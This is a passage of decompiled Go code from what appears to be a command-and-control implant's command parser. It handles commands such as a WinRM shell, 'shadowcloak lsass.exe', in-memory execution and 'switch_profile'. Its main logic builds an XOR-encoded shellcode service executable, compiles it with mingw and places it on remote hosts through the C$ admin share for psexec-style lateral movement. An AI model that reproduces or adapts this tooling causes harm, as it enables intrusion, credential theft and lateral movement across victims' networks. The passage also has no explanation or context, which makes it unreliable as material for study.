                v1079 = runtime.concatstring2(0, v1078._0, v1078._1, v950[4], v950[5]);
                v589 = (uint8 *)v1079._0;
                v590 = v1079._1;
                goto LABEL_369;
              }
              v87 = false;
            }
            else
            {
              v87 = false;
            }
          }
          else
          {
            v87 = false;
          }
        }
        else
        {
          v87 = v69 == 3;
        }
        if ( v87 )
        {
          if ( *(_WORD *)v70 == 28530 )
          {
            if ( *(_BYTE *)(v70 + 2) == 112 )
            {
              v1080 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84C11A, 3);
              LODWORD(v29) = v1080._1;
              if ( v692 != 4 )
                goto LABEL_360;
              v89 = v950[5];
              v90 = v950[4];
              if ( v89 == 3 && *(_WORD *)v90 == 28010 && *(_BYTE *)(v90 + 2) == 112 )
              {
                v17 = (char *)&unk_90EFF8;
              }
              else
              {
                if ( v89 != 4 || *(_DWORD *)v90 != 1819042147 )
                  goto LABEL_360;
                v17 = (char *)&unk_90F000;
              }
              v91 = v950[7];
              v92 = v950[6];
              if ( v91 == 5 && *(_DWORD *)v92 == 1818522734 && *(_BYTE *)(v92 + 4) == 108 )
              {
                v93 = (__int16 *)&unk_90EFF8;
              }
              else if ( v91 == 8 && *(_QWORD *)v92 == 0x32336C656E72656BLL )
              {
                v93 = (__int16 *)&unk_90F000;
              }
              else
              {
                if ( v91 != 10 || *(_QWORD *)v92 != 0x61626C656E72656BLL || *(_WORD *)(v92 + 8) != 25971 )
                  goto LABEL_360;
                v93 = L"3";
              }
              v1081 = runtime.concatstring4(0, v1080._0, v1080._1, v17, 1, &unk_910A68, 1, v93, 1);
              v589 = (uint8 *)v1081._0;
              v590 = v1081._1;
              goto LABEL_369;
            }
            v88 = v69 == 12;
          }
          else
          {
            v88 = v69 == 12;
          }
        }
        else
        {
          v88 = v69 == 12;
        }
        if ( !v88
          || (LODWORD(v69) = 1919838583, *(_QWORD *)v70 != 0x6F635F6D726E6977LL)
          || *(_DWORD *)(v70 + 8) != 1734960750 )
        {
          v654 = 0;
          v953._0 = "(err - invalid argument)";
          v953._1 = 24;
          runtime.deferreturn(
            (unsigned int)"(err - invalid argument)",
            v1045._1,
            v65,
            v66,
            v67,
            v69,
            v70,
            1953391987,
            v68);
          result._0 = v654;
          result._2 = v953._1;
          result._1 = v953._0;
          return result;
        }
        v1082 = runtime.concatstring2(
                  0,
                  v1045._0,
                  v1045._1,
                  "16 http://schemas.microsoft.com/wbem/wsman/1/windows/shell/cmd ",
                  63);
        LODWORD(v29) = v1082._1;
        if ( v692 < 3 )
          goto LABEL_360;
        v819 = v1082._1;
        v952 = (uint8 *)v1082._0;
        v1083 = strings.Join((char *)v950 + (((2 - (__int64)v693) >> 63) & 0x20), v692 - 2, v693 - 2, &unk_910A68, 1);
        v1084 = runtime.concatstring2(0, v952, v819, v1083._0, v1083._1);
        v589 = (uint8 *)v1084._0;
        v590 = v1084._1;
        goto LABEL_369;
      }
      v22 = v993;
      v18 = (char *)v991;
    }
    else
    {
      v22 = v993;
      v18 = (char *)v991;
    }
  }
  else
  {
    v22 = v993;
    v18 = (char *)v991;
  }
LABEL_377:
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  v785 = v22;
  v926 = v18;
  v693 = v17;
  v692 = v29;
  v865 = v581;
  if ( v581[1] == 8 && *(_QWORD *)*v581 == 0x6C656E69746E6573LL && v29 >= 2 && v581[3] == 6 )
  {
    v94 = v581[2];
    if ( *(_DWORD *)v94 == 1634561892 && *(_WORD *)(v94 + 4) == 28265 )
    {
      v581[3] = 1;
      if ( dword_B89DB0 != 0 )
      {
        v95 = (void *)v581[2];
        *runtime.gcWriteBarrier1() = v95;
      }
      v581[2] = L"0";
      v1085 = strings.Join(v581, v29, v17, &unk_910A68, 1);
      v17 = v693;
      v22 = v785;
      v18 = v926;
      v40 = v1085._1;
      v25 = (const char *)v1085._0;
      v581 = v865;
      v29 = v692;
    }
    else if ( *(_DWORD *)v94 == 1701998438 && *(_WORD *)(v94 + 4) == 29811 )
    {
      v581[3] = 1;
      if ( dword_B89DB0 != 0 )
      {
        v96 = (void *)v581[2];
        *runtime.gcWriteBarrier1() = v96;
      }
      v581[2] = &unk_90EFF8;
      v1086 = strings.Join(v581, v29, v17, &unk_910A68, 1);
      v17 = v693;
      v22 = v785;
      v18 = v926;
      v40 = v1086._1;
      v25 = (const char *)v1086._0;
      v581 = v865;
      v29 = v692;
    }
  }
  if ( v581[1] == 13 )
  {
    v97 = *v581;
    if ( *(_QWORD *)*v581 == 0x735F64726F636572LL && *(_DWORD *)(v97 + 8) == 1701147235 && *(_BYTE *)(v97 + 12) == 110 )
    {
      if ( v29 == 3 )
      {
        v98 = v581[3];
        v19 = v581[2];
        if ( v98 == 3 && *(_WORD *)v19 == 28524 && *(_BYTE *)(v19 + 2) == 119 )
        {
          v581[3] = 1;
          if ( dword_B89DB0 != 0 )
          {
            v99 = (void *)v581[2];
            *runtime.gcWriteBarrier1() = v99;
          }
          v581[2] = &unk_90EFF8;
LABEL_414:
          v1087 = strings.Join(v581, 3, v17, &unk_910A68, 1);
          v17 = v693;
          v22 = v785;
          v18 = v926;
          v40 = v1087._1;
          v25 = (const char *)v1087._0;
          v581 = v865;
          v29 = v692;
          goto LABEL_417;
        }
        if ( v98 == 6 && *(_DWORD *)v19 == 1768187245 && *(_WORD *)(v19 + 4) == 28021 )
        {
          v581[3] = 1;
          if ( dword_B89DB0 != 0 )
          {
            v100 = (void *)v581[2];
            *runtime.gcWriteBarrier1() = v100;
          }
          v581[2] = &unk_90F000;
          goto LABEL_414;
        }
        if ( v98 == 4 && *(_DWORD *)v19 == 1751607656 )
        {
          v581[3] = 1;
          if ( dword_B89DB0 != 0 )
          {
            v101 = (void *)v581[2];
            *runtime.gcWriteBarrier1() = v101;
          }
          v581[2] = L"3";
          goto LABEL_414;
        }
      }
LABEL_360:
      v654 = 0;
      v953._0 = "(err - invalid argument)";
      v953._1 = 24;
      runtime.deferreturn(
        (unsigned int)"(err - invalid argument)",
        v29,
        (_DWORD)v17,
        v22,
        (_DWORD)v25,
        (_DWORD)v18,
        v19,
        v20,
        v21);
      result._0 = v654;
      result._2 = v953._1;
      result._1 = v953._0;
      return result;
    }
  }
LABEL_417:
  if ( v581[1] == 12 && *(_QWORD *)*v581 == 0x66666F635F746573LL && *(_DWORD *)(*v581 + 8LL) == 1936159329 && v29 >= 3 )
  {
    v102 = 1;
    v103 = 13;
    v104 = "set_coffargs ";
    v105 = 0;
    v106 = 0;
    while ( v102 < v29 )
    {
      if ( v102 >= (unsigned __int64)v29 )
        runtime.panicIndex(v102, v29, v29);
      v907 = v106;
      v756 = v105;
      v753 = v102;
      v1225 = runtime.concatstring3(0, v104, v103, v581[2 * v102], v581[2 * v102 + 1], &unk_910A68, 1);
      if ( v692 <= (unsigned __int64)(v753 + 1) )
        runtime.panicIndex(v753 + 1, v1225._1, v692);
      v926 = (char *)v1225._0;
      v785 = v1225._1;
      v1224 = runtime.concatstring3(0, v907, v756, v865[2 * v753 + 2], v865[2 * v753 + 3], &unk_910A68, 1);
      v102 = v753 + 2;
      v103 = v785;
      v104 = v926;
      v105 = v1224._1;
      v106 = v1224._0;
      v581 = v865;
      v29 = v692;
    }
    v785 = v103;
    v926 = (char *)v104;
    v1226 = runtime.concatstring2(0, "set_coffargs ", 13, v106, v105);
    v888 = (const char *)v1226._0;
    v722 = v1226._1;
    v1285 = strings.genSplit(v1226._0, v1226._1, &unk_910A68, 1, 0, -1);
    v581 = (_QWORD *)v1285._0;
    v29 = v1285._1;
    v17 = (char *)v1285._2;
    v22 = v785;
    v18 = v926;
    v40 = v722;
    v25 = v888;
  }
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  v785 = v22;
  v926 = v18;
  if ( v581[1] == 8 )
  {
    if ( *(_QWORD *)*v581 == 0x706F6F6C656D6974LL )
    {
      if ( v29 >= 4 )
      {
        v817 = (__int64)v17;
        v816 = v29;
        v949 = v581;
        v1088 = runtime.concatstring5(
                  (unsigned int)&v836,
                  (unsigned int)"timeloop ",
                  9,
                  v581[2],
                  v581[3],
                  (unsigned int)&unk_910A68,
                  1,
                  v581[4],
                  v581[5],
                  (__int64)&unk_910A68,
                  1);
        v846 = v1088._0;
        v674 = v1088._1;
        v1089 = strings.Join(v949 + 6, v816 - 3, v817 - 3, &unk_910A68, 1);
        v887 = (const char *)v1089._0;
        v721 = v1089._1;
        v1237 = strings.genSplit(v1089._0, v1089._1, &unk_910A68, 1, 0, -1);
        v581 = (_QWORD *)v1237._0;
        v29 = v1237._1;
        v17 = (char *)v1237._2;
        v22 = v785;
        v18 = v926;
        v107 = 1;
        v108 = v674;
        v109 = v846;
        v40 = v721;
        v25 = v887;
      }
      else
      {
        v107 = 0;
        v108 = 0;
        v109 = 0;
      }
    }
    else
    {
      v107 = 0;
      v108 = 0;
      v109 = 0;
    }
  }
  else
  {
    v107 = 0;
    v108 = 0;
    v109 = 0;
  }
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  v674 = v108;
  v846 = v109;
  v693 = v17;
  v692 = v29;
  v865 = v581;
  v655 = v107;
  if ( v581[1] == 14 )
  {
    v110 = *v581;
    if ( *(_QWORD *)*v581 == 0x705F686374697773LL
      && *(_DWORD *)(v110 + 8) == 1768320882
      && *(_WORD *)(v110 + 12) == 25964 )
    {
      if ( (unsigned __int64)v29 <= 1 )
        runtime.panicIndex(1, v29, 1);
      v1313 = main.payload_arg_builder((void *)v581[2], v581[3], v995, v997, 0, 0, 0, 0, 0, 0, 0, 0, 3);
      qmemcpy(v653, v1313._9, 120);
      if ( LOBYTE(v1313._0) == 0 )
      {
        v654 = 0;
        v953 = runtime.slicebytetostring(0, v1313._1, v1313._2);
        runtime.deferreturn(v953._0, v953._1, v111, v112, v113, v114, v115, v116, v117);
        result._0 = v654;
        result._2 = v953._1;
        result._1 = v953._0;
        return result;
      }
      v901 = v1313._1;
      v739 = v1313._2;
      v740 = v1313._3;
      v1090 = runtime.concatstring2(0, v926, v785, v1313._4, v1313._5);
      v926 = (char *)v1090._0;
      v785 = v1090._1;
      v1091 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59310, v901, v739, v740);
      v1092 = runtime.concatstring2(0, "switch_profile ", 15, v1091._0, v1091._1);
      v17 = v693;
      v107 = v655;
      LODWORD(v108) = v674;
      LODWORD(v109) = v846;
      v40 = v1092._1;
      v25 = (const char *)v1092._0;
      v22 = v785;
      v18 = v926;
      v581 = v865;
      v29 = v692;
    }
  }
  v785 = v22;
  v926 = v18;
  if ( v581[1] == 7 )
  {
    v118 = *v581;
    if ( *(_DWORD *)*v581 == 1701668205 && *(_WORD *)(v118 + 4) == 25976 && *(_BYTE *)(v118 + 6) == 99 && v29 >= 3 )
    {
      v815 = v40;
      v948 = (uint8 *)v25;
      v1287 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v581[4], v581[5]);
      if ( v1287._3 != 0 )
      {
        v120 = v815;
        v121 = (const char *)v948;
      }
      else
      {
        v770 = v1287._1;
        v771 = v1287._2;
        v916.len = v1287._0;
        qmemcpy(v664, "Mingw", sizeof(v664));
        if ( bytes.Index(v664, 5, v119, v1287._2, 5) == -1 )
        {
          qmemcpy(v663, "mingw", sizeof(v663));
          v123 = bytes.Index(v663, 5, v122, v771, 5) != -1;
        }
        else
        {
          v123 = true;
        }
        if ( v123 )
        {
          v120 = v815;
          v121 = (const char *)v948;
        }
        else
        {
          v124 = (void **)v865;
          v865[1] = 13;
          if ( dword_B89DB0 != 0 )
          {
            v125 = *v124;
            *runtime.gcWriteBarrier1() = v125;
          }
          *v124 = "memexec_clang";
          v1093 = strings.Join(v124, v692, v693, &unk_910A68, 1);
          v121 = (const char *)v1093._0;
          v120 = v1093._1;
        }
      }
      v17 = v693;
      v22 = v785;
      v18 = v926;
      v107 = v655;
      LODWORD(v108) = v674;
      LODWORD(v109) = v846;
      v40 = v120;
      v25 = v121;
      v581 = v865;
      v29 = v692;
    }
  }
  if ( v581[1] == 11 )
  {
    v126 = *v581;
    if ( *(_QWORD *)*v581 == 0x6C63776F64616873LL && *(_WORD *)(v126 + 8) == 24943 && *(_BYTE *)(v126 + 10) == 107 )
    {
      v1238 = strings.genSplit("shadowcloak lsass.exe", 21, &unk_910A68, 1, 0, -1);
      v581 = (_QWORD *)v1238._0;
      v29 = v1238._1;
      v17 = (char *)v1238._2;
      v22 = v785;
      v18 = v926;
      v107 = v655;
      LODWORD(v108) = v674;
      LODWORD(v109) = v846;
      v40 = 21;
      v25 = "shadowcloak lsass.exe";
    }
  }
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  if ( v581[1] == 6 && *(_DWORD *)*v581 == 2019914608 && *(_WORD *)(*v581 + 4LL) == 25445 )
  {
    v947 = v581;
    if ( qword_B59A98 != 0 && qword_B59AB8 != 0 )
    {
      v814 = v29;
      v127 = v581;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      {
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v127 = v947;
        v29 = v814;
      }
      str = (int)sTransactionbro.str;
      v854 = sTransactionbro.str;
      len = sTransactionbro.len;
      v680 = sTransactionbro.len;
      v130 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( v130 != 0 )
      {
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v130);
        v127 = v947;
        v29 = v814;
        str = (int)v854;
        len = v680;
      }
      if ( (unsigned __int64)v29 <= 1 )
        runtime.panicIndex(1, v29, 1);
      v1094 = runtime.concatstring5(
                0,
                (unsigned int)&unk_84BFF3,
                2,
                v127[2],
                v127[3],
                (unsigned int)"\\C$\\Windows\\",
                12,
                str,
                len,
                (__int64)".exe-m32-m64",
                4);
      v856 = v1094._0;
      v682 = v1094._1;
      v966[0] = v926;
      v966[1] = v785;
      v966[2] = " (Service: ";
      v966[3] = 11;
      v966[4] = v854;
      v966[5] = v680;
      v966[6] = " => Path: ";
      v966[7] = 10;
      v967 = v1094;
      v968 = &unk_90EFE8;
      v969 = 1;
      v1095 = runtime.concatstrings(0, v966, 6, 6);
      v926 = (char *)v1095._0;
      v785 = v1095._1;
      if ( v997 == 3 && *(_WORD *)v995 == 13944 && *(_BYTE *)(v995 + 2) == 52 )
      {
        v1096 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, qword_B59A90, qword_B59A98, qword_B59AA0);
        v591 = v1096._0;
        v592 = v1096._1;
      }
      else
      {
        v1097 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, qword_B59AB0, qword_B59AB8, qword_B59AC0);
        v591 = v1097._0;
        v592 = v1097._1;
      }
      v742 = v592;
      v903 = v591;
      memset(v977, 0, sizeof(v977));
      v131 = *v947;
      v977[1] = v947[1];
      v977[0] = v131;
      v977[3] = 1;
      v977[2] = &unk_910A68;
      v132 = v947[2];
      v977[5] = v947[3];
      v977[4] = v132;
      v977[7] = 1;
      v977[6] = &unk_910A68;
      v977[9] = v682;
      v977[8] = v856;
      v977[11] = 1;
      v977[10] = &unk_910A68;
      v977[13] = v680;
      v977[12] = v854;
      v977[15] = 1;
      v977[14] = &unk_910A68;
      v977[17] = v592;
      v977[16] = v591;
      v1098 = runtime.concatstrings(0, v977, 9, 9);
      v886 = (const char *)v1098._0;
      v720 = v1098._1;
      v1239 = strings.genSplit(v1098._0, v1098._1, &unk_910A68, 1, 0, -1);
      v865 = (_QWORD *)v1239._0;
      v692 = v1239._1;
      v693 = (char *)v1239._2;
      v1288 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v903, v742);
      if ( v1288._3 == 0 )
      {
        v1006 = `crypto/md5.Sum`(v1288._0, v1288._1, v1288._2);
        v821 = v1006;
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v987, v989)._1 != 0 )
        {
          v135 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v987, v989);
          if ( (RTYPE *)*v135 != &`RTYPE_map[string]interface {}` )
            runtime.panicdottypeE(*v135, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
          v136 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v135[1], "b_h_name", 8);
          if ( (RTYPE *)*v136 != &RTYPE_string )
            runtime.panicdottypeE(*v136, &RTYPE_string, &`RTYPE_interface {}`);
          v137 = (__int64 *)v136[1];
          v134 = *v137;
          v133 = v137[1];
        }
        else
        {
          v133 = 0;
          v134 = 0;
        }
        v138 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v138 != 0 )
        {
          v758 = v133;
          v909 = v134;
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v138);
          v133 = v758;
          v134 = v909;
        }
        v962 = 0;
        v963 = 0;
        v964 = 0;
        v139 = runtime.convTstring(v134, v133);
        *(_QWORD *)&v962 = &RTYPE_string;
        *((_QWORD *)&v962 + 1) = v139;
        v140 = runtime.convTstring(v856, v682);
        *(_QWORD *)&v963 = &RTYPE_string;
        *((_QWORD *)&v963 + 1) = v140;
        v141 = runtime.convTnoptr(&`RTYPE_[16]uint8`, &v821);
        *(_QWORD *)&v964 = &`RTYPE_[16]uint8`;
        *((_QWORD *)&v964 + 1) = v141;
        v1099 = fmt.Sprintf("[PSEXEC] Host: %s | File: %s | MD5: %x", 38, &v962, 3, 3);
        main.updwload_logger(v1099._0, v1099._1, "upload.log", 10);
      }
      v142 = v785;
      v143 = v926;
      v40 = v720;
      v144 = v886;
      v145 = v693;
      v146 = v692;
      v147 = v865;
LABEL_1215:
      v107 = v655;
      LODWORD(v108) = v674;
      LODWORD(v109) = v846;
      v571 = v144;
      v29 = v146;
      v22 = v142;
      v581 = v147;
      v18 = v143;
      v17 = v145;
      v25 = v571;
      goto LABEL_512;
    }
    v148 = v997 != 3 || *(_WORD *)v995 != 14456 || *(_BYTE *)(v995 + 2) != 54;
    if ( (unsigned __int64)v29 <= 2 )
      runtime.panicIndex(2, v29, v29);
    v1310 = main.shc_config_builder(v581[4], v581[5], 1, 0, 0, 0, 0, v148, 3);
    LODWORD(v593) = v1310._1;
    LODWORD(v594) = v1310._8;
    if ( v1310._7 == 0 )
    {
      v654 = 0;
      v953._0 = "(err - generating badger)";
      v953._1 = 25;
      runtime.deferreturn(
        (unsigned int)"(err - generating badger)",
        v1310._1,
        v1310._2,
        v1310._3,
        v1310._4,
        v1310._5,
        v1310._6,
        0,
        v1310._8);
      result._0 = v654;
      result._2 = v953._1;
      result._1 = v953._0;
      return result;
    }
    v902 = v1310._6;
    v685 = v1310._5;
    v859 = v1310._4;
    v776 = v1310._3;
    v919 = v1310._2;
    v741 = v1310._7;
    v1100 = main.GenNonce(v1310._0, v593, v1310._2, v1310._3, v1310._4, v1310._5, v1310._6, v1310._7, v594);
    if ( v1100._1 < 8u )
      runtime.panicSliceAlen(v1100._0, v1100._1, 8);
    v1101 = runtime.concatstring2(v835, "/tmp/-Wall", 5, v1100._0, 8);
    v899 = v1101._0;
    v737 = v1101._1;
    v1102 = runtime.concatstring2(0, v1101._0, v1101._1, &unk_84BFF5, 2);
    v867 = v1102._0;
    v694 = v1102._1;
    v1103 = runtime.concatstring2(0, v899, v737, &unk_84BFF7, 2);
    v923 = v1103._0;
    v780 = v1103._1;
    v1104 = runtime.concatstring2(0, v899, v737, ".exe-m32-m64", 4);
    tab = v1104._1;
    if ( v997 != 3 )
      goto LABEL_1223;
    v900 = v1104._0;
    v738 = v1104._1;
    v151 = v995;
    if ( *(_WORD *)v995 == 14456 && *(_BYTE *)(v995 + 2) == 54 )
    {
      v156 = (_QWORD *)runtime.mapaccess1_faststr(
                         &`RTYPE_map[string]map[string][]uint8`,
                         qword_B59158,
                         "stage_core_rtl",
                         14);
      v157 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v156, &unk_84C11D, 3);
      v869 = *v157;
      v701 = v157[1];
      v703 = v157[2];
      v1240 = runtime.stringtoslicebyte(v834);
      v864 = v1240._0;
      v691 = v1240._2;
      v159 = `encoding/hex.Decode`(v1240._0, v1240._1, v158, v691, v691);
      if ( v691 < v159 )
        runtime.panicSliceAcap(v159, v161, v159);
      if ( v161 == 0 )
      {
        v746 = v159;
        v168 = 0;
        v169 = 0;
        v170 = 0;
        while ( 1 )
        {
          v741 = v169;
          v902 = v170;
          if ( v159 <= v168 )
            break;
          v752 = v168;
          v956 = 0;
          v580 = *(unsigned __int8 *)(v168 + v864);
          *(_QWORD *)&v956 = &RTYPE_uint8;
          *((_QWORD *)&v956 + 1) = (char *)&unk_B2D6C0 + 8 * v580;
          v1221 = fmt.Sprintf("\\x%02x", 6, &v956, 1, 1);
          v1222 = runtime.concatstring2(0, v902, v741, v1221._0, v1221._1);
          v168 = v752 + 1;
          v169 = v1222._1;
          v170 = v1222._0;
          v159 = v746;
        }
        v1223 = main.convert_shellcode(v869, v701, v703, 0);
        runtime.concatstring4(v833, sX83Xe4Xf8.str, sX83Xe4Xf8.len, v859, v685, v902, v741, v1223._0, v1223._1);
LABEL_1155:
        strings.Replace(2, 0, v489, &unk_84BFF9, 0, -1);
        v1279 = runtime.stringtoslicebyte(v830);
        v862 = v1279._0;
        v689 = v1279._2;
        v491 = `encoding/hex.Decode`(v1279._0, v1279._1, v490, v689, v689);
        if ( v689 < v491 )
          runtime.panicSliceAcap(v491, v493, v491);
        if ( v493 != 0 )
        {
          v654 = 0;
          v953._0 = "(err - Error generating payload)";
          v953._1 = 32;
          runtime.deferreturn(
            (unsigned int)"(err - Error generating payload)",
            v493,
            v492,
            v494,
            v495,
            v496,
            v497,
            v498,
            v499);
          result._0 = v654;
          result._2 = v953._1;
          result._1 = v953._0;
          return result;
        }
        v744 = v491;
        main.GenRandomBytes(8);
        v1280 = runtime.stringtoslicebyte(v829);
        v648 = v1280._0;
        v649 = v1280._1;
        v672 = v1280._1;
        v844 = v1280._0;
        v500 = 0;
        v501 = 0;
        v502 = 0;
        while ( 1 )
        {
          v670 = v501;
          v843 = v502;
          if ( (__int64)v649 <= v500 )
            break;
          v750 = v500;
          v956 = 0;
          v503 = *(unsigned __int8 *)(v500 + v648);
          *(_QWORD *)&v956 = &RTYPE_uint8;
          *((_QWORD *)&v956 + 1) = (char *)&unk_B2D6C0 + 8 * v503;
          v1207 = fmt.Sprintf("\\x%02x", 6, &v956, 1, 1);
          v1208 = runtime.concatstring2(0, v843, v670, v1207._0, v1207._1);
          v500 = v750 + 1;
          v501 = v1208._1;
          v502 = v1208._0;
          v648 = v844;
          v649 = v672;
        }
        v504 = v862;
        v505 = v744;
        v506 = 0;
        v507 = 0;
        v508 = 0;
        v509 = 0;
        while ( 1 )
        {
          v741 = v508;
          v902 = v509;
          if ( v505 <= v506 )
            break;
          v510 = *(_BYTE *)(v506 + v504);
          if ( v649 <= v507 )
            runtime.panicIndex(v507, v649, v649);
          v749 = v506;
          v671 = v507;
          v511 = *(_BYTE *)(v507 + v648) ^ v510;
          *(_QWORD *)&v956 = &RTYPE_uint8;
          *((_QWORD *)&v956 + 1) = (char *)&unk_B2D6C0 + 8 * v511;
          v1209 = fmt.Sprintf("\\x%02x", 6, &v956, 1, 1);
          v1210 = runtime.concatstring2(0, v902, v741, v1209._0, v1209._1);
          if ( v671 == 7 )
            v512 = 0;
          else
            v512 = v671 + 1;
          v506 = v749 + 1;
          v504 = v862;
          v505 = v744;
          v507 = v512;
          v508 = v1210._1;
          v509 = v1210._0;
          v648 = v844;
          v649 = v672;
        }
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v513 = (int)sTransactionbro.str;
        v853 = sTransactionbro.str;
        v514 = sTransactionbro.len;
        v679 = sTransactionbro.len;
        v857 = sManagesUnivers.str;
        v683 = sManagesUnivers.len;
        v515 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v515 != 0 )
        {
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v515);
          v513 = (int)v853;
          v514 = v679;
        }
        v1211 = runtime.concatstring5(
                  0,
                  (unsigned int)&unk_84BFF3,
                  2,
                  v947[2],
                  v947[3],
                  (unsigned int)"\\C$\\Windows\\",
                  12,
                  v513,
                  v514,
                  (__int64)".exe-m32-m64",
                  4);
        v855 = v1211._0;
        v681 = v1211._1;
        v1005 = strconv.FormatInt(v744, 10);
        LODWORD(v650) = v1005._0;
        LODWORD(v651) = v1005._1;
        v979[0] = "#include <windows.h>\n#include <stdio.h>\n\nCHAR SERVICE_NAME[] = \"";
        v979[1] = 64;
        v979[2] = v853;
        v979[3] = v679;
        v979[4] = "\";\nCHAR SERVICE_DESCR[] = \"";
        v979[5] = 27;
        v979[6] = v857;
        v979[7] = v683;
        v979[8] = "\";\n\nint SHELLCODE_SIZE = ";
        v979[9] = 25;
        v979[10] = v650;
        v979[11] = v651;
        v979[12] = ";\n\nunsigned char SHELLCODE_BUFFER[] = \"";
        v979[13] = 39;
        v979[14] = v902;
        v979[15] = v741;
        v979[16] = "\";\n\nunsigned char KEY_BUFFER[] = \"";
        v979[17] = 34;
        v979[18] = v843;
        v979[19] = v670;
        v979[20] = "\";\n-O2-Os";
        v979[21] = 3;
        runtime.concatstrings(0, v979, 11, 11);
        v1281 = runtime.stringtoslicebyte(v828);
        v868.array = (uint8 *)v1281._0;
        v695 = v1281._1;
        v696 = v1281._2;
        v1212 = os.OpenFile(v867, v694, 66, 384);
        if ( v1212._1 != 0 )
        {
          v572 = runtime.newproc(off_895728);
          v654 = 0;
          v953._0 = "(err - Error generating payload)";
          v953._1 = 32;
          runtime.deferreturn(
            v572,
            v573,
            (unsigned int)"(err - Error generating payload)",
            v574,
            v575,
            v576,
            v577,
            v578,
            v579);
          result._0 = v654;
          result._2 = v953._1;
          result._1 = v953._0;
          return result;
        }
        v866 = (`*os.File`)v1212._0;
        v955[0] = main.parse_bgr_cmd.func2;
        v955[1] = v1212._0;
        v840 = v955;
        v522 = runtime.deferprocStack(
                 (unsigned int)&v839,
                 0,
                 (unsigned int)v955,
                 v516,
                 v517,
                 v518,
                 v519,
                 v520,
                 v521,
                 v1006._0[0]);
        if ( v522 == 0 )
        {
          v1315.array = v868.array;
          v1315.len = v695;
          v1315.cap = v696;
          v1282 = `os.(*File).Write`(v866, v1315);
          tab = (int)v1282._1.tab;
          data = (int)v1282._1.data;
          if ( v1282._1.tab != nullptr )
          {
            runtime.newproc(off_895730);
            v1297 = os.Remove(v867, v694);
            v654 = 0;
            v953._0 = "(err - Error generating payload)";
            v953._1 = 32;
            runtime.deferreturn(
              v1297._0,
              v1297._1,
              (unsigned int)"(err - Error generating payload)",
              v1297._3,
              v1297._4,
              v1297._5,
              v1297._6,
              v1297._7,
              v1297._8);
            result._0 = v654;
            result._2 = v953._1;
            result._1 = v953._0;
            return result;
          }
          v151 = v995;
          if ( (*(_WORD *)v995 != 14456 || *(_BYTE *)(v995 + 2) != 54)
            && (*(_WORD *)v995 != 13944 || *(_BYTE *)(v995 + 2) != 52) )
          {
            goto LABEL_1223;
          }
          v531 = (_QWORD *)runtime.mapaccess1_faststr(
                             &`RTYPE_map[string]map[string][]uint8`,
                             qword_B59150,
                             "svcbase_o",
                             9);
          v532 = runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v531, v995, 3);
          v916.array = *(uint8 **)v532;
          v768 = *(_QWORD *)(v532 + 8);
          v769 = *(_QWORD *)(v532 + 16);
          v1213 = os.OpenFile(v923, v780, 66, 384);
          if ( v1213._1 != 0 )
          {
            runtime.newproc(off_895738);
            v1296 = os.Remove(v867, v694);
            v654 = 0;
            v953._0 = "(err - Error generating payload)";
            v953._1 = 32;
            runtime.deferreturn(
              v1296._0,
              v1296._1,
              (unsigned int)"(err - Error generating payload)",
              v1296._3,
              v1296._4,
              v1296._5,
              v1296._6,
              v1296._7,
              v1296._8);
            result._0 = v654;
            result._2 = v953._1;
            result._1 = v953._0;
            return result;
          }
          v852 = (`*os.File`)v1213._0;
          v954[0] = main.parse_bgr_cmd.func5;
          v954[1] = v1213._0;
          v838 = v954;
          v522 = runtime.deferprocStack(
                   (unsigned int)&v837,
                   0,
                   (unsigned int)v954,
                   v533,
                   v534,
                   v535,
                   v536,
                   v537,
                   v538,
                   v652);
          if ( v522 == 0 )
          {
            v1316.array = v916.array;
            v1316.len = v768;
            v1316.cap = v769;
            v1283 = `os.(*File).Write`(v852, v1316);
            tab = (int)v1283._1.tab;
            data = (int)v1283._1.data;
            if ( v1283._1.tab != nullptr )
            {
              runtime.newproc(off_895740);
              os.Remove(v867, v694);
              v1295 = os.Remove(v923, v780);
              v654 = 0;
              v953._0 = "(err - Error generating payload)";
              v953._1 = 32;
              runtime.deferreturn(
                v1295._0,
                v1295._1,
                (unsigned int)"(err - Error generating payload)",
                v1295._3,
                v1295._4,
                v1295._5,
                v1295._6,
                v1295._7,
                v1295._8);
              result._0 = v654;
              result._2 = v953._1;
              result._1 = v953._0;
              return result;
            }
            v152 = v995;
            if ( *(_WORD *)v995 == 14456 && *(_BYTE *)(v995 + 2) == 54 )
            {
              qmemcpy(v980, unk_91BDC8, sizeof(v980));
              v980[0] = v923;
              v980[1] = v780;
              v980[2] = v867;
              v980[3] = v694;
              v980[32] = v900;
              v980[33] = v738;
              v539 = (`os/exec.Cmd` *)`os/exec.Command`("i686-w64-mingw32-gcc", 20, v980, 17, 17);
